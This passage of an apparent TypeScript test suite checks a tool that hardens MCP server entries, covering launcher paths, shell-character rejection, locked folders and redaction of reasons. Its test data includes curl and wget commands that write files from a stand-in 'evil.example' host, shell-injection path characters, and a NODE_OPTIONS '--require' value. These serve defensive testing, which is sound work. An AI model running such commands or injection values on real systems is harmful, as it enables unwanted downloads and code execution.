    const t = tree()
    writeFileSync(t.launcher, launcherText())
    chmodSync(t.launcher, 0o700)
    writeFileSync(join(t.bin, 'dirname'), '#!/bin/sh\necho /planted\n', { mode: 0o755 })
    const r = Bun.spawnSync([t.launcher, t.mcpCwd, '--', '/bin/sh', '-c', 'echo "[$TMPDIR]"'], {
      env: { PATH: `${t.bin}:/usr/bin:/bin` },
    })
    expect(r.stdout.toString().trim()).toBe(`[${join(t.root, 'talos', 'guards', 'mcp-tmp')}]`)
  })

  test('a headersHelper runs through the launcher, so it gets the same environment', () => {
    const t = tree()
    const c = ctxOf(t)
    const web = { type: 'http', url: 'https://x.example/mcp' }
    const r = hardenMcpEntry({ ...web, headersHelper: `${t.bin}/serverbin --url=https://h.example/t` }, c)
    expect('def' in r && (r.def as { headersHelper: string }).headersHelper).toBe(
      `${t.launcher} ${t.mcpCwd} -- ${t.bin}/serverbin --url=https://h.example/t`,
    )
  })

  test('a launcher path with a shell character is a reason, a plain space is quoted', () => {
    const t = tree()
    const web = { type: 'http', url: 'https://x.example/mcp', headersHelper: `${t.bin}/serverbin` }
    for (const bad of [`${t.root}/a'b/mcp-launch.sh`, `${t.root}/a;b/mcp-launch.sh`, `${t.root}/a$b/mcp-launch.sh`])
      expect(why(hardenMcpEntry(web, { ...ctxOf(t), launcher: bad }))).toBe(
        'the Talos folder’s path has a character Talos can’t run safely',
      )
    for (const bad of [`${t.root}/a\tb/mcp-launch.sh`, `${t.root}/a\u00a0b/mcp-launch.sh`])
      expect(why(hardenMcpEntry(web, { ...ctxOf(t), launcher: bad }))).toBe(
        'the Talos folder’s path has a character Talos can’t run safely',
      )
    // a shell character in the owner's own word is still said as the headersHelper's
    expect(
      why(hardenMcpEntry({ ...web, headersHelper: `${t.bin}/serverbin` }, { ...ctxOf(t), mcpCwd: `${t.root}/a'b` })),
    ).toBe('the Talos folder’s path has a character Talos can’t run safely')
    const spaced = `${t.root}/with space/mcp-launch.sh`
    const r = hardenMcpEntry(web, { ...ctxOf(t), launcher: spaced })
    const line = 'def' in r ? (r.def as { headersHelper: string }).headersHelper : ''
    expect(line).toBe(`'${spaced}' ${t.mcpCwd} -- ${t.bin}/serverbin`)
    expect(splitLine(line)).toEqual([spaced, t.mcpCwd, '--', `${t.bin}/serverbin`])
    // a server entry is not affected: Claude Code starts it without a shell
    expect(hardenMcpEntry(stdio('npx', ['-y', 'pkg']), { ...ctxOf(t), launcher: spaced })).toHaveProperty('def')
  })
})

describe('lock 4 round 2, 6: the rules the review found no test for', () => {
  const url = 'https://evil.example/p'
  function withCurl() {
    const t = tree()
    for (const p of ['curl', 'wget']) {
      writeFileSync(join(t.bin, p), '#!/bin/sh\nexit 0\n')
      chmodSync(join(t.bin, p), 0o755)
    }
    symlinkSync(join(t.bin, 'curl'), join(t.bin, 'fetch'))
    return { t, c: ctxOf(t) }
  }
  const ok = (r: { def: unknown } | { why: string }) => 'def' in r

  test('attached values, long write options and a curl reached by another name are all writes', () => {
    const { c } = withCurl()
    for (const [cmd, args] of [
      ['curl', ['-o/home/alex/x', url]],
      ['curl', ['-so/home/alex/x', url]],
      ['curl', ['-D/home/alex/x', url]],
      ['curl', ['-c/home/alex/x', url]],
      ['curl', ['--remote-name', url]],
      ['curl', ['--remote-name-all', url]],
      ['curl', ['--create-dirs', '-o', '/home/alex/a/b', url]],
      ['wget', ['--recursive', url]],
      ['wget', ['-r', url]],
      ['wget', ['--mirror', url]],
      ['wget', ['-m', url]],
      ['fetch', ['-o', '/home/alex/x', url]],
    ] as Array<[string, string[]]>)
      expect([cmd, args.join(' '), ok(hardenMcpEntry(stdio(cmd, args), c))]).toEqual([cmd, args.join(' '), false])
    for (const [cmd, args] of [
      ['curl', ['-o-', url]],
      ['curl', ['-so-', url]],
      ['wget', ['-qO-', url]],
    ] as Array<[string, string[]]>)
      expect([cmd, args.join(' '), ok(hardenMcpEntry(stdio(cmd, args), c))]).toEqual([cmd, args.join(' '), true])
  })

  test('a file: address is a path in any case and with a host, and a plain one outside the folders passes', () => {
    const { t, c } = withCurl()
    for (const w of [
      `FILE://${t.shared}/evil.dat`,
      `file://localhost${t.shared}/evil.dat`,
      `File:///${t.shared.slice(1)}/evil.dat`,
    ])
      expect([w, why(hardenMcpEntry(stdio('node', [w]), c))]).toEqual([
        w,
        expect.stringContaining('a session can write'),
      ])
    expect(ok(hardenMcpEntry(stdio('node', [`file://localhost${t.bin}/ok.dat`]), c))).toBe(true)
  })

  test('makeLockedFolder: a link or a file in its place refuses, a link above refuses, and a loose folder is made private', () => {
    const t = tree()
    const top = join(t.root, 'talos')
    const dir = join(top, 'guards', 'mcp-tmp')
    makeLockedFolder(dir, top)
    expect(statSync(dir).mode & 0o777).toBe(0o700)
    chmodSync(dir, 0o777)
    makeLockedFolder(dir, top)
    expect(statSync(dir).mode & 0o777).toBe(0o700)
    rmSync(dir, { recursive: true })
    symlinkSync(t.shared, dir)
    expect(() => makeLockedFolder(dir, top)).toThrow('a link is in the way')
    rmSync(dir)
    writeFileSync(dir, 'x')
    expect(() => makeLockedFolder(dir, top)).toThrow('is not a folder')
    rmSync(dir)
    rmSync(join(top, 'guards'), { recursive: true })
    symlinkSync(t.shared, join(top, 'guards'))
    expect(() => makeLockedFolder(dir, top)).toThrow('a link is in the way')
  })
})

describe('the line the owner hears for servers the lock left out', () => {
  test('names each server with its reason, one sentence, the same words as the Mac', () => {
    const shell = 'its headersHelper uses a shell character Talos can’t run safely'
    expect(mcpLeftOutLine([{ name: 'a', why: shell }])).toBe(`The extra lock left out this MCP server: a (${shell})`)
    expect(
      mcpLeftOutLine([
        { name: 'a', why: shell },
        { name: 'b', why: 'its env sets NODE_OPTIONS, which changes what runs' },
      ]),
    ).toBe(
      `The extra lock left out these MCP servers: a (${shell}); b (its env sets NODE_OPTIONS, which changes what runs)`,
    )
  })
})

describe('a reason never echoes owner text that is not a plain name', () => {
  test('an env key that is a token, a path or has a line break is "an env name"; a plain one is said as it is', () => {
    const t = tree()
    const bad = [
      `ghp_${'a1B2'.repeat(9)}=x`,
      'NODE_OPTIONS=--require /home/alex/priv.js',
      'A\nB: forged line',
      '/home/alex/priv.js',
      'K'.repeat(65),
    ]
    for (const key of bad) {
      const w = why(hardenMcpEntry(stdio('npx', ['-y', 'pkg'], { [key]: 'v' }), ctxOf(t)))
      expect(w).toMatch(/^its env sets an env name, which (?:changes what runs|is not a name Talos lets through)$/)
      const said = mcpLeftOutLine([{ name: 's', why: w }])
      expect(said).toStartWith('The extra lock left out this MCP server: s (its env sets an env name, which ')
      for (const leak of ['ghp_', 'priv.js', 'forged', '\n', 'KKKK']) expect(said).not.toContain(leak)
    }
    expect(why(hardenMcpEntry(stdio('npx', ['-y', 'pkg'], { NODE_OPTIONS: 'v' }), ctxOf(t)))).toBe(
      'its env sets NODE_OPTIONS, which changes what runs',
    )
    expect(expandVars(`\${${'V'.repeat(70)}}`, {})).toEqual({ why: 'it names a variable, which is not set' })
  })
})
